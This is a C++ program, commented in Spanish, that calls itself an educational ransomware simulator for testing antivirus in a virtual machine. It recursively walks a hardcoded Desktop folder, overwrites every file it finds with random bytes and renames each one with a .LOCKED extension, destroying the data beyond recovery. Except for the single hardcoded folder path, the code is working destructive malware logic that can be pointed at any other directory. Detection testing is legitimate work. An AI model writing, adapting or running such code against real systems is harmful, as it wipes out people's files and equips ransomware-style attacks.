#include <windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <filesystem>
#include <fstream>
#include <random>

namespace fs = std::filesystem;

// --- CONFIGURACIÓN DEL ATAQUE ---
// ATENCIÓN: Solo atacaremos esta carpeta para no destruir tu VM.
const std::string TARGET_FOLDER = "C:\\Users\\Admin\\Desktop\\MisDocumentosFalsos";

// Generador de caos (Bytes aleatorios)
void GenerateChaos(std::vector<unsigned char>& buffer, int size) {
    static std::random_device rd;
    static std::mt19937 gen(rd());
    static std::uniform_int_distribution<> dis(0, 255);

    for (int i = 0; i < size; i++) {
        buffer[i] = (unsigned char)dis(gen);
    }
}

void EncryptFile(const fs::path& filePath) {
    try {
        std::string pathStr = filePath.string();
        std::cout << "[ENCRIPTANDO] " << pathStr << "... ";

        // 1. Abrir el archivo para lectura/escritura binaria
        std::fstream file(pathStr, std::ios::in | std::ios::out | std::ios::binary);
        if (!file.is_open()) {
            std::cout << "Error al abrir." << std::endl;
            return;
        }

        // 2. Obtener tamaño
        file.seekg(0, std::ios::end);
        std::streampos fileSize = file.tellg();
        file.seekg(0, std::ios::beg);

        if (fileSize == 0) return;

        // 3. Generar buffer de caos del mismo tamaño
        // (Simulamos un cifrado fuerte sobrescribiendo con ruido)
        std::vector<unsigned char> chaosBuffer(fileSize);
        GenerateChaos(chaosBuffer, (int)fileSize);

        // 4. SOBRESCRIBIR EL ARCHIVO (Aquí es donde el Antivirus debe saltar)
        file.write((char*)chaosBuffer.data(), fileSize);
        file.close();

        // 5. Cambiar nombre (La firma del ransomware)
        fs::path newPath = filePath;
        newPath.replace_extension(".LOCKED");
        fs::rename(filePath, newPath);

        std::cout << "HECHO." << std::endl;
    }
    catch (const std::exception& e) {
        std::cout << "Fallo: " << e.what() << std::endl;
    }
}

void ScanAndDestroy(const std::string& folderPath) {
    if (!fs::exists(folderPath)) {
        std::cout << "Creando carpeta de victimas: " << folderPath << std::endl;
        fs::create_directories(folderPath);
        std::cout << "Pon archivos dentro de esa carpeta antes de correr el virus." << std::endl;
        return;
    }

    // Recorrer recursivamente
    for (const auto& entry : fs::recursive_directory_iterator(folderPath)) {
        if (entry.is_regular_file()) {
            // No nos encriptamos a nosotros mismos ni a cosas ya encriptadas
            if (entry.path().extension() != ".LOCKED" && entry.path().extension() != ".exe") {
                EncryptFile(entry.path());
            }
        }
    }
}

int main() {
    std::cout << "=========================================" << std::endl;
    std::cout << "    SIMULADOR DE RANSOMWARE (EDUCATIVO)  " << std::endl;
    std::cout << "=========================================" << std::endl;
    std::cout << "OBJETIVO: " << TARGET_FOLDER << std::endl;
    std::cout << "ADVERTENCIA: Los archivos seran destruidos." << std::endl;
    std::cout << "Presiona ENTER para iniciar el ataque..." << std::endl;
    std::cin.get();

    ScanAndDestroy(TARGET_FOLDER);

    std::cout << "\nATAQUE COMPLETADO. Tus archivos han sido cifrados." << std::endl;
    system("pause");
    return 0;
}